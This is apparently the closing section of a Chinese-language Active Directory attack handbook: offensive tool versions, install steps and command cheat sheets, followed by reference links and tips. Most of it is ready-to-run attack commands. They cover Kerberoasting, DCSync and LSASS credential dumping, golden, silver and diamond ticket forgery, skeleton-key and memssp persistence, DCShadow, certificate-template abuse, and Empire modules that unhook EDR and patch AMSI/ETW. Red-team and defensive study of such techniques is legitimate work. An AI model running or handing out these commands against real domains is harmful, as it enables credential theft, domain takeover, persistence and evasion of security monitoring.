```

---

## 8. 工具链最新版速查

### 工具版本概览 (2025-2026)

| 工具 | 最新版 | 日期 | 核心变化 |
|------|--------|------|----------|
| **Impacket** | v0.13.0 | 2025-10 | 共享日志层, Sapphire Ticket(`ticketer.py`), 标准化 `-ts`/`-debug` |
| **Certipy** | v5.0.0+ | 2025+ | ESC1-11, `shadow` 模块 |
| **certipy-merged** | - | 2025+ | ESC1-15 (zimedev fork) |
| **NetExec** | v1.1.0 | 2025 | S4U2Self/Proxy, schtask_as, BloodHound owned标记 |
| **BloodHound CE** | v9.2.0 | 2026-05 | OpenHound, 增量边缘更新, Cypher增强 |
| **SharpHound** | v2.13.0 | 2026-05 | Azure Hybrid, IWA认证 |
| **Rubeus** | 持续更新 | 2025+ | Diamond `/ldap` PAC改进 |
| **Mimikatz** | 2.2.0+ | 2025+ | DCSync, Golden/Silver/Diamond |
| **Empire** | v6.6.0 | 2026-04 | 49新模块, 8 BOFs, 性能改进 |
| **Hashcat** | v7.0.0 | 2025 | NTLMv2 3x加速, 内存重写 |
| **BloodHound.py** | 最新 | 2025+ | Linux采集 |
| **Soaphound.py** | 新工具 | 2026 | ADWS采集 (Kerberos支持) |
| **KrbRelayUp** | 最新 | 2025 | ShadowCred+ADCS Bypass |

### 8.1 Impacket v0.13.0

```bash
# 安装
pip install impacket==0.13.0
# 或: git clone https://github.com/fortra/impacket && cd impacket && pip install .

# 新增功能:
# - ticketer.py: Sapphire Ticket (-impersonate 标志)
# - 标准化 -ts/-debug 跨所有脚本
# - LDAP 登录处理统一化
# - GetUserSPNs.py: auth 解析 bug 修复

# 常用模块速查:
impacket-GetNPUsers        # AS-REP Roast
impacket-GetUserSPNs        # Kerberoast (支持 -stealth, -no-pre-auth)
impacket-secretsdump       # DCSync (双倍速度 + SID 查找)
impacket-ticketer           # 票据伪造 (+Sapphire)
impacket-rbcd              # RBCD 配置
impacket-ntlmrelayx         # NTLM 中继
impacket-psexec             # PSExec
impacket-wmiexec            # WMI 执行 (Kerberos 修复)
impacket-smbserver          # SMB 服务器
impacket-findDelegation     # 委派枚举
impacket-raiseChild.py      # 子域->父域提权
impacket-lookupsid          # SID 枚举
```

### 8.2 NetExec v1.1.0

```bash
# 安装
pip install netexec
# 或: git clone https://github.com/NetExec/NetExec && cd NetExec && pip install .

# 新增功能 (v1.1.0 - nxc4u):
# S4U2Self/S4U2Proxy 扩展
# Schtask_as 模块 (用户模拟)
# BloodHound "owned" 自动标记
# FTP 上传/下载
# WinRM 稳定性改进

# 常用模块:
nxc smb target -u user -p pass --shares  # 枚举共享
nxc smb target -u user -p pass -M enum_av  # 枚举杀软
nxc smb target -u user -p pass -M spooler  # 检查打印机服务
nxc smb target -u user -p pass -M gpp_autologin  # GPP 密码

nxc ldap dc -u user -p pass --bloodhound  # BH 采集
nxc ldap dc -u user -p pass -M laps  # LAPS
nxc ldap dc -u user -p pass -M kerberoast  # Kerberoast
nxc ldap dc -u user -p pass -M asreproast  # ASREPRoast
nxc ldap dc -u user -p pass -M rbcd  # RBCD 配置
nxc ldap dc -u user -p pass -M gpo_abuse  # GPO 滥用
nxc ldap dc -u user -p pass --users  # 枚举用户
nxc ldap dc -u user -p pass --groups  # 枚举组
nxc ldap dc -u user -p pass -M maq  # MachineAccountQuota

nxc winrm target -u user -p pass -X whoami  # WinRM 执行
nxc ssh target -u user -p pass -x whoami  # SSH 执行
nxc mssql target -u sa -p pass -q "SELECT @@version"  # SQL 查询
```

### 8.3 Empire v6.6.0

```bash
# 安装
git clone --recursive https://github.com/BC-SECURITY/Empire.git
cd Empire
./setup/checkout-latest-tag.sh
./ps-empire install -y
./ps-empire server

# 新增模块 (v6.6.0):
# 49 个 Atomic Red Team 模块
# 8 个 BOF 模块 (unhook, patchit, inject_amsi_bypass, inject_etw_bypass, credman, handlekatz, bofroast, nanodump)

# 关键 AD 模块:
usemodule powershell/credentials/mimikatz/dcsync
usemodule powershell/credentials/mimikatz/golden_ticket
usemodule powershell/credentials/mimikatz/silver_ticket
usemodule powershell/situational_awareness/network/powerview/get_user
usemodule powershell/situational_awareness/network/bloodhound/invoke_bloodhound
usemodule powershell/trollsigned/kerberos_ticket_usage

# BOF 模块 (免 .NET):
usemodule bof/defense/unhook           # 刷新 DLL 移除 EDR 钩子
usemodule bof/defense/patchit          # AMSI + ETW patch
usemodule bof/credentials/bofroast     # BOF Kerberoast
usemodule bof/credentials/handlekatz   # LSASS 句柄复制
usemodule bof/credentials/nanodump     # LSASS minidump
```

### 8.4 Certipy 命令速查

```bash
certipy find -u [REDACTED-EMAIL] -p password -dc-ip <IP> -vulnerable -stdout
certipy req -u [REDACTED-EMAIL] -p password -ca DOMAIN-CA -template User -upn [REDACTED-EMAIL]
certipy auth -pfx admin.pfx -dc-ip <IP>
certipy shadow auto -u [REDACTED-EMAIL] -p password -account TARGET$
certipy relay -ca ca.domain.local -template DomainController
certipy template -u [REDACTED-EMAIL] -p password -template VulnTemplate -save-old
certipy ca -u [REDACTED-EMAIL] -p password -ca DOMAIN-CA -add-officer user
certipy forge -ca-pfx ca.pfx -upn [REDACTED-EMAIL]
```

### 8.5 Rubeus 命令速查

```powershell
Rubeus.exe kerberoast /outfile:hashes.txt
Rubeus.exe asreproast /outfile:hashes.txt /format:hashcat
Rubeus.exe diamond /krbkey:<aes> /user:low /password:pass /enctype:aes /domain:dom /dc:dc /ticketuser:admin /ptt /ldap
Rubeus.exe golden /rc4:<hash> /user:admin /domain:dom /sid:S-1-5-21-XX /sids:S-1-5-21-YY-519 /ptt
Rubeus.exe silver /service:cifs/dc /rc4:<hash> /user:admin /domain:dom /sid:S-1-5-21-XX /ptt
Rubeus.exe s4u /user:svc /impersonateuser:admin /msdsspn:cifs/dc /altservice:ldap /ptt
Rubeus.exe asktgt /user:user /rc4:<hash> /domain:dom /ptt
Rubeus.exe asktgs /service:cifs/dc /ticket:<base64> /ptt
Rubeus.exe monitor /interval:5 /nowrap
Rubeus.exe ptt /ticket:<base64>
```

### 8.6 Mimikatz 命令速查

```powershell
mimikatz # privilege::debug
mimikatz # token::elevate

# 凭据提取
mimikatz # sekurlsa::logonpasswords
mimikatz # lsadump::lsa /inject
mimikatz # lsadump::sam
mimikatz # lsadump::cache

# DCSync
mimikatz # lsadump::dcsync /domain:domain.local /user:krbtgt
mimikatz # lsadump::dcsync /domain:domain.local /user:administrator

# 票据
mimikatz # kerberos::golden /user:admin /domain:dom /sid:S-1-5-21-XX /krbtgt:<hash> /ptt
mimikatz # kerberos::golden /user:admin /domain:dom /sid:S-1-5-21-XX /sids:S-1-5-21-PARENT-519 /krbtgt:<hash> /ptt
mimikatz # kerberos::tgt

# 持久化
mimikatz # misc::skeleton
mimikatz # misc::memssp
mimikatz # lsadump::trust /patch

# DCShadow
mimikatz # lsadump::dcshadow /object:CN=admin,CN=Users,DC=dom /attribute:servicePrincipalName /value:test

# 证书
mimikatz # crypto::certificates /export /systemstore:local_machine /store:MY
```

### 8.7 BloodHound CE + SharpHound 采集策略

**分层采集模型 (推荐, 2025-2026):**

```
Tier 0 采集器:
- 服务账户: gMSA 或 Protected User 成员
- 采集: ACL, Group, LocalAdmin, Session, Trusts
- 频率: 每周

Tier 1 采集器:
- 标准域用户账户
- 采集: ACL, Group, Session
- 频率: 每月

Tier 2 采集器:
- 只读域用户或机器账户
- 采集: DCOnly
- 频率: 按需
```

```powershell
# 最小权限采集 (ADCS 路径需要 Authenticated User)
SharpHound.exe -c ACL,Group,Trusts,DCOnly

# 完整采集
SharpHound.exe -c All

# 仅采集证书相关
SharpHound.exe -c ACL,Group --ADCSEnabled
```

```bash
# Linux 采集
bloodhound-python -u user -p password -d domain.local -dc dc.domain.local -c All -ns <IP>

# Soaphound (2026, ADWS 协议, 支持 Kerberos)
soaphound -u [REDACTED-EMAIL] -p PASSWORD -d domain.local --collect All
```

---

## 附录: 关键参考资料

| 资源 | 链接 |
|------|------|
| Impacket 发布页 | https://github.com/fortra/impacket/releases |
| Certipy Wiki | https://github.com/ly4k/Certipy/wiki |
| certipy-merged (ESC12-15) | https://github.com/zimedev/certipy-merged |
| NetExec Wiki | https://www.netexec.wiki |
| NetExec GitHub | https://github.com/NetExec/NetExec |
| BloodHound CE 发布说明 | https://example.com/resources/release-notes/summary |
| Empire 发布页 | https://github.com/BC-SECURITY/Empire/releases |
| KrbRelayUp | https://github.com/sliverarmory/KrbRelayUp |
| Relayer Bible | https://github.com/rootsecdev/relay_bible |
| Coercer | https://github.com/p0dalirius/Coercer |
| Soaphound.py | https://example.com/project/soaphound-py/ |
| DCShadow (Python) | https://github.com/ShutdownRepo/dcshadow |
| SpecterOps AORTA (2025) | https://example.com/blog/2025/06/25/untrustworthy-trust-builders/ |
| Huntress Diamond Ticket | https://example.com/blog/recutting-the-kerberos-diamond-ticket |
| itm8 信任账户攻击 | https://example.com/articles/sid-filter-as-security-boundary-between-domains-part-7 |
| Semperis SyncJacking | https://example.com/blog/syncjacking-azure-ad-account-takeover/ |
| Cymulate CNAME 中继 | https://example.com/blog/kerberos-authentication-relay-via-cname-abuse/ |
| CVE-2025-55241 (Actor Token) | https://example.com/microsoft-entra-id-vulnerability-let-attackers-escalate-privileges-to-global-admin-role/ |
| CVE-2025-54918 (LDAP Bypass) | https://example.com/blog/cve-2025-54918-ldap-signing-channel-binding-misconfiguration-detection-remediation |
| Hashcat 7.0.0 | https://example.com |
| CQURE S4U2Self 深入 | https://example.com/hacks/64-Attacking-AD-Kerberos-Delegation/ |
| 7ASecurity Diamond vs Golden (2026) | https://example.com/blog/2026/06/diamond-ticket-vs-golden-ticket-why-your-soc-is-blind/ |

---

> **最终提示 (2026年6月):**
> 1. Diamond/Sapphire Ticket 完全取代 Golden/Silver Ticket — 隐蔽性显著提升
> 2. AD CS 仍是最高频提权路径 (ESC1-15), 尤其 ESC15 (CVE-2024-49019)
> 3. Shadow Credentials + PKINIT 绕过 Protected Users 组
> 4. CVE-2025-54918 和 CVE-2026-20929 使 NTLM/Kerberos 中继绕过传统签名保护
> 5. Entra ID 攻击重心转向 SyncJacking / Actor Token / SP Hijacking (云原生)
> 6. AORTA 攻击表明 Account Operators 组是新的高价值目标
> 7. Empire v6.6.0 的 BOF 模块实现无 .NET CLR 的 AD 攻击
> 8. NetExec 已取代 CrackMapExec, 新增 S4U/S4U2Proxy 委派支持
